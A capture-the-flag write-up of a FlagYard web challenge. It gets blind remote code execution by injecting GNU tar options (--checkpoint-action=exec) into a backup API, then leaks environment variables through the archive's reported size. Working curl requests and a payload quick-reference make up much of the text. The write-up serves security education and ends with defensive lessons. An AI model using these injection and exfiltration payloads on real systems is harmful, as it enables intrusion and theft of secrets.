# SnapArchive (FlagYard) — Blind RCE via tar Argument Injection + a sizeBytes Side-Channel

**Target:** `http://e444b2721a5c2b304de4f20c9f386197.playat.flagyard.com` — SnapArchive v1.4.2 ("Personal document backup service")
**Flag:** `FlagY{f806...}`
**Difficulty (my take):** Medium — the pieces are simple, but the environment fights you.

## TL;DR

The `/api/backup` endpoint passes the user-controlled `files[]` array **directly as argv to GNU tar** (`execFile`-style, no shell). That gives argument injection, and GNU tar's `--checkpoint-action=exec=` turns it into full RCE. The catch: every request runs in a **fresh environment** (serverless-style), so you can never download the archive you just created. Instead I turned the archive's reported `sizeBytes` into a covert channel — `truncate -s` the archive to `2^52 | <payload>` inside a checkpoint exec, and the JSON response leaks the number back. 6 bytes per request was enough to dump `env`, which held the flag.

---

## 1. Recon

The homepage is a single-page app whose JS reveals the whole API surface:

| Endpoint | Purpose |
|---|---|
| `GET/POST /api/files` | list / upload text documents |
| `GET /api/files/<name>` | view a document |
| `GET/POST /api/backup` | list / create archives |
| `GET /api/backup/<name>` | download an archive |
| `GET /api/info` | service info |

`/api/info` leaks storage paths immediately:

```json
{
  "service": "SnapArchive", "version": "1.4.2",
  "storage": {
    "uploadsDir": "/tmp/data/uploads",
    "backupsDir": "/tmp/data/backups"
  }
}
```

### First surprise: state does not persist

Upload a file, list files again → it's gone. `uptimeSeconds` is always `0`. `readme.txt`'s mtime changes on every request. DNS gives two LB IPs (`8.213.85.133`, `8.213.32.163`), but pinning each IP changes nothing.

**Conclusion: every request executes in a fresh environment** (serverless cold start). That single fact shapes the whole exploit:

- upload-then-backup flows are useless,
- download-after-create is useless,
- the exploit must be **entirely self-contained in one request**,
- the only output channel is the JSON the app returns.

## 2. Mapping the backup endpoint

```bash
curl -s -X POST "$B/api/backup" -H 'content-type: application/json' \
     -d '{"archiveName":"zt","files":["readme.txt"]}'
# {"success":true,"archive":{"name":"zt.tar.gz","path":"/tmp/data/backups/zt.tar.gz","sizeBytes":244}}
```

So it builds a `.tar.gz` and returns the archive's **path and sizeBytes**. Note both — they matter later.

Edge cases:

| Input | Result |
|---|---|
| missing file | `502 "Backup process failed. Check that all selected files exist..."` |
| `archiveName: ""` | falls back to `backup-<timestamp>.tar.gz` |
| `archiveName: "t7$(sleep 4)"` | **sanitized**, falls back to timestamp name |

The archive name is sanitized. What about the `files[]` entries?

## 3. Ruling out the easy stuff

**Shell injection — dead end.** Timing probes with `sleep 4` on both `archiveName` and each `files` entry showed no delay at all. The app isn't interpolating input into a shell string; it's (most likely) `execFile('tar', args)`. No shell metacharacters are interpreted — because there's no shell… *in the app*. (tar itself runs one later — foreshadowing.)

**Path traversal on the read endpoints — dead end.** `/api/files/../../etc/passwd`, `..%2f..%2f`, `....//`, `%00` — all normalized/sanitized to the basename:

```json
{"success":false,"error":"File not found: /tmp/data/uploads/passwd"}
```

**But the failure messages leak the resolved path**, which is a nice debug oracle.

## 4. Tar argument injection — confirmed

If `files[]` entries go straight to tar's argv, tar *options* should be accepted:

```bash
# tar exits 0 after printing version, no archive created -> app blows up
curl -s -X POST "$B/api/backup" -H 'content-type: application/json' \
     -d '{"archiveName":"o","files":["readme.txt","--version"]}'      # -> 500

curl -s -X POST "$B/api/backup" -H 'content-type: application/json' \
     -d '{"archiveName":"o","files":["readme.txt","--bogus-option"]}' # -> 502, tar exit 2
```

A `--version` causing a 500 is the smoking gun: **our strings reach tar verbatim as arguments.**

### Arbitrary file inclusion via `-C`

`-C dir` changes tar's working directory. Injecting it lets me pack any file on disk:

```bash
curl -s -X POST "$B/api/backup" -H 'content-type: application/json' \
     -d '{"archiveName":"o","files":["-C","/","etc/hostname","-C","tmp/data/uploads","readme.txt"]}'
# sizeBytes: 310   (baseline with readme.txt alone: 244)
```

244 → 310 means `/etc/hostname` really got packed. Even better, this doubles as an **existence oracle**:

- file exists → `success:true` + inflated `sizeBytes`
- file missing → `502` (tar exits non-zero)

```bash
ex() { curl -s -X POST "$B/api/backup" -H 'content-type: application/json' \
       -d "{\"archiveName\":\"o\",\"files\":[\"-C\",\"/\",\"$1\",\"-C\",\"tmp/data/uploads\",\"readme.txt\"]}"; }
```

No flag at `/flag`, `/flag.txt`, `/root/flag.txt`, `/home/*`, `/app/flag.txt` … but `/proc/self/environ` packs fine. Remember that.

## 5. From argument injection to RCE

### Attempt 1: `-I` / `--use-compress-program` — dead end

The classic trick: `--use-compress-program='sh -c "cmd"'` hijacks the compression subprocess. But the app already passes its own compression flag, so tar refuses:

```
tar: Conflicting compression options
```

(Verified locally with GNU tar 1.35 — same behaviour.)

### Attempt 2: checkpoint actions — jackpot

GNU tar runs `--checkpoint-action=exec=<cmd>` through `/bin/sh -c`. Locally:

```bash
tar -czf a3.tar.gz -b 1 --checkpoint=1 \
    "--checkpoint-action=exec=sh -c 'id > /tmp/pwned 2>&1'" big.bin   # /tmp/pwned written
```

Two problems to solve remotely:

1. **Archives are tiny** (~250 bytes) — default checkpoints (every 10 records) never fire. Fix: `-b 1` → checkpoint every 512-byte record → a tiny archive still fires ~4 checkpoints.
2. **The command runs, but I can't see output** (can't download the archive — fresh env per request).

First, does it even execute remotely? Timing oracle:

```bash
curl -s -X POST "$B/api/backup" -H 'content-type: application/json' \
  -d '{"archiveName":"o","files":["-b","1","--checkpoint=1",
       "--checkpoint-action=exec=sleep 5",
       "-C","/","tmp/data/uploads/readme.txt"]}'
# baseline (no exec):      0.97s
# with exec=sleep 5:      20.62s  ->  ~4 checkpoints x 5s = RCE confirmed
```

## 6. Building the exfil channel: `sizeBytes` as a covert pipe

I have arbitrary command execution and one scalar in the response — the archive's `sizeBytes`. Can I *control* that scalar from inside the checkpoint exec?

Yes — the checkpoint fires while tar still holds the archive file open, and tar's remaining writes (a few hundred bytes at low offsets) can't overwrite a bigger file:

```bash
curl -s -X POST "$B/api/backup" -H 'content-type: application/json' \
  -d '{"archiveName":"o","files":["-b","1","--checkpoint=1",
       "--checkpoint-action=exec=head -c 12345 /dev/zero > /tmp/data/backups/o.tar.gz",
       "-C","/","tmp/data/uploads/readme.txt"]}'
# {"archive":{"sizeBytes":12345}}   <- exactly what I wrote
```

**Arbitrary integers, round-tripped through the response.** Next: return *computed* values, not just constants, using sparse files so sizes can be huge without writing bytes:

```json
["-b","1","--checkpoint=1",
 "--checkpoint-action=exec=sh -c 'truncate -s $(( 1099511627776 | (7*6) )) /tmp/data/backups/o.tar.gz'",
 "-C","/","tmp/data/uploads/readme.txt"]
```

`sizeBytes` → `1099511627776 + 42`. Sparse truncation worked all the way to `9007199254740991` (2^53−1), which is also the safe integer limit of JSON numbers.

### One number per request → 6 bytes

Pack command output byte-by-byte with `od`, then combine via positional parameters:

```sh
set -- $(printf ABC | od -An -tu1)          # $1=65 $2=66 $3=67
truncate -s $(( 4503599627370496 | (${1:-0})<<16 | (${2:-0})<<8 | (${3:-0}) )) ARCHIVE
```

The helper (python) does:

1. **size probe** — `set -- $(<cmd> | wc -c)` → `sizeBytes - 2^52` = output length
2. **chunks** — for each 6-byte window at offset *k*: `set -- $(<cmd> | tail -c +k | head -c 6 | od -An -tu1)` → `sizeBytes - 2^52` = the packed integer → decode to bytes (parallel requests, fresh envs never clash)
3. reassemble stdout

### Shell constraints that cost real time (learn the hard way)

- **No single quotes** inside the command — the whole thing is wrapped in `sh -c '...'`.
- **Never nest `$(...)` inside `$(( ))`** on this target (`$(( 1 | $(cmd) ))` → parse error). Pass values via `set -- $(...)` and use positional params in arithmetic.
- `od -An -tu1` output word-splits cleanly; `(${N:-0})` gives the default. Watch the syntax: `(${1:-0})`, **not** `(${1}:-0)` — my generator had that typo for an hour and every generated chunk failed while every hand-typed probe passed.
- Each `files[]` entry ≤ **300 chars** (app-side validation).
- **Unique archive name per request.** During bursts the platform serves *warm* containers; with a fixed name, two concurrent requests race on the same file and corrupt each other's answer.
- **Pace the requests (~2 s).** After big bursts the app starts returning degraded-but-plausible replies (`sizeBytes` of a plain tar, i.e. ~237) — looks like success, is garbage.

## 7. Getting the flag

```bash
python3 exfil.py dump 'printf ABC'     # -> ABC        (self-test)
python3 exfil.py dump 'id'             # -> uid=1000(bun) gid=1000(bun)  (Bun.js runtime)
python3 exfil.py dump 'env'
```

```
TAR_ARCHIVE=/tmp/data/backups/xa1eadbed.tar.gz
DATA_DIR=/tmp/data
TAR_FORMAT=gnu
DYN_FLAG=FlagY{f806...}
TAR_BLOCKING_FACTOR=1
PWD=/app
TAR_CHECKPOINT=4
TAR_VERSION=1.35
TAR_SUBCOMMAND=-c
```

(`TAR_*` vars are tar's own checkpoint-exec environment; `DYN_FLAG` is the app's.)

```bash
python3 exfil.py dump 'printenv DYN_FLAG'
# FlagY{f806...}
```

## Takeaways

1. **Array parameters passed to `execFile` are not automatically safe.** "No shell injection" is not "no injection" — CLI argument injection is a whole class of its own, and tools like tar/curl/zip/ffmpeg ship with dangerously powerful flags (`--checkpoint-action`, `--use-compress-program`, `-oProxyCommand`, `--config`…).
2. **Whitelist at the boundary.** Validate each array element as a *filename* (basename, no leading `-`, exists under the storage dir) before it becomes an argv entry.
3. **Any attacker-controlled scalar in a response can be a side channel.** We never read a byte of output back — a file *size* was enough. Blind RCE doesn't need a callback if the app echoes something you can influence.
4. Serverless-style CTF instances change the game: build the whole exploit into a single request, and design your oracle around what the response already gives you.

## Payload quick-reference

```jsonc
// recon: does tar accept our args? (500 = yes)
{"archiveName":"o","files":["readme.txt","--version"]}

// arbitrary file include + existence oracle
{"archiveName":"o","files":["-C","/","etc/hostname","-C","tmp/data/uploads","readme.txt"]}

// RCE timing proof
{"archiveName":"o","files":["-b","1","--checkpoint=1",
  "--checkpoint-action=exec=sleep 5","-C","/","tmp/data/uploads/readme.txt"]}

// sizeBytes oracle (exact control)
{"archiveName":"o","files":["-b","1","--checkpoint=1",
  "--checkpoint-action=exec=head -c 12345 /dev/zero > /tmp/data/backups/o.tar.gz",
  "-C","/","tmp/data/uploads/readme.txt"]}

// data exfil (6 bytes packed)
{"archiveName":"x7f3a91c2","files":["-b","1","--checkpoint=1",
  "--checkpoint-action=exec=sh -c 'set -- $(env|head -c 6|od -An -tu1);truncate -s $((4503599627370496|(${1:-0})<<40|(${2:-0})<<32|(${3:-0})<<24|(${4:-0})<<16|(${5:-0})<<8|(${6:-0}))) /tmp/data/backups/x7f3a91c2.tar.gz'",
  "-C","/","tmp/data/uploads/readme.txt"]}
```
